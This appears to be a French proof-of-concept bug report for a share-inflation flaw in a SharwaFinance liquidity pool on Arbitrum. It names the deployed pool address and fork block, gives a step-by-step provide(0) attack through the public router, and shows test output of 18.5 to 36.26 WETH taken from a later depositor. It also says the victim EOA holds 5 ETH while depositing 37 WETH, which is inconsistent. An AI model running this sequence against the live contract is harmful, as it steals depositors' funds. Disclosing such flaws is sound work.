# PoC fork — norekt / SharwaFinance LiquidityPool (Arbitrum, bloc 536954561)

## Bug

`LiquidityPool.provide(uint amount)` (contracts/LiquidityPool.sol, ligne ~158) :

```solidity
uint totalLiquidity = getTotalLiquidity();
require(totalLiquidity + amount <= maximumPoolCapacity, "Maximum liquidity has been achieved!");
poolToken.transferFrom(msg.sender, address(this), amount);
currentPoolBalance += amount;
uint shareChange = totalLiquidity > 0
    ? (depositShare * amount) / totalLiquidity
    : 1e18;                                  // <-- aucun require(amount > 0)
require(shareChange > 0, "zero shares minted");
_mint(msg.sender, shareChange);
depositShare += shareChange;
```

Quand le pool est vide (`getTotalLiquidity() == 0`), `provide(0)` minta 1e18 shares
sans rien apporter. Le pool WETH `0xE79826F7e7813c306e11095929e023F8FdbBFec3`
est vide au bloc 536954561 (getTotalLiquidity = depositShare = currentPoolBalance = 0).

`provide` est `onlyRole(PROTOCOL_ROUTER_ROLE)`, mais le routeur public
`OneClickLiquidityPoolRouter` (0x0F19…5AdD) expose :
  - `provide(address token, uint amount)` → `OneClickLiquidityPool.provide(msg.sender, token, amount, msg.sender)`
  - `withdraw(address token, uint poolTokenAmount)` → idem
et ne met aucun plancher sur `amount`.

## Séquence

1. Attaquant (0 capital) : `Router.provide(WETH, 0)` → `OneClickLiquidityPool.provide` (rôle
   PROTOCOL_ROUTER) → `LiquidityPool.provide(0)` → 1e18 shares à l'attaquant.
   Effet secondaire : `approve(pool, 0)` efface l'allowance max du OneClickLiquidityPool
   → le chemin `provideETH()` (qui ne ré-approuve pas) revert ensuite.
2. Une victime dépose 37 WETH (capacité max de la pool) via `Router.provide(WETH, 37 ether)` (chemin ERC20, qui ré-approuve) :
   comme `getTotalLiquidity()` vaut toujours 0 avant ce dépôt, elle ne reçoit que 1e18 shares
   (branche forfaitaire), soit 50 % du pool.
3. L'attaquant approuve `OneClickLiquidityPool` puis `Router.withdraw(WETH, 1e18)`
   → `amountWithdraw = 1e18 * 37e18 / 2e18 = 18.5 WETH` vers l'attaquant.

## Résultat du test (`forge test -vv`)

```
[PASS] test_provideZeroInflation()
  attacker shares after provide(WETH, 0): 1000000000000000000
  victim shares for 37 ETH: 1000000000000000000
  attacker WETH profit: 18500000000000000000   (18.5 WETH)
```

## Variante amplifiée (test_manyProvideZeroNearlyDrainsDeposit)

`provide(0)` n'est pas limité à un appel : l'attaquant peut empiler N appels (coût = gas
seulement, shares conservées de block en block). depositShare = N*1e18 ; la victime reçoit
toujours 1e18 shares ; l'attaquant retire N/(N+1) du dépôt.
Avec 49 appels et 37 WETH déposés → **36.26 WETH** (≈ 53 900 € au cours du 27/12) au lieu de 18.5.

```
[PASS] test_manyProvideZeroNearlyDrainsDeposit()
  attacker shares after 49 x provide(WETH, 0): 49000000000000000000
  attacker WETH profit (after 49 x provide(0)): 36260000000000000000
```

## Limites honnêtes

- Le gain vient d'un déposant **ultérieur** (la pool WETH est vide au bloc du fork).
  Sans dépôt futur, pas de profit : c'est un vol de déposant (share inflation), pas un vol
  des fonds déjà présents du protocole.
- La victime est simulée dans le test (EOA avec 5 ETH : `vm.deal` + `approve` + `provide`).
- Pas de vm.store, pas de vm.etch, pas de vm.mockCall ; l'attaquant ne reçoit aucun capital.
